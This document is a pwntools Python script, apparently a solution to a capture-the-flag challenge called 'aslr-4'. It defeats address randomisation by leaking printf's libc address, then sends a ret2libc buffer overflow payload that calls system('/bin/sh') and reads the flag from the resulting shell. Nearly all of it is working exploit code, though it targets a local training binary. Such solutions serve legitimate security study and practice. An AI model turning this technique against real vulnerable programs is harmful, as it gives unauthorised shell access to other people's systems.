from pwn import *
import re

io = process('./aslr-4')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')

# leaking the address of printf
io.recvuntil(b"printf ")
leak = int(io.recvline().strip(), 16) # get the address as an int for subtraction
libc_base = leak - libc.symbols['printf'] # leaked - static = base

system_addr = libc_base + libc.symbols['system']
bin_sh_addr = libc_base + next(libc.search(b"/bin/sh"))
exit_addr = libc_base + libc.symbols['exit']

offset = 80 # 0x4c + 4

# Payload from previous challenges
payload = b"A" * offset
payload += p32(system_addr)
payload += p32(exit_addr)
payload += p32(bin_sh_addr)

io.sendlineafter(b"name:", payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
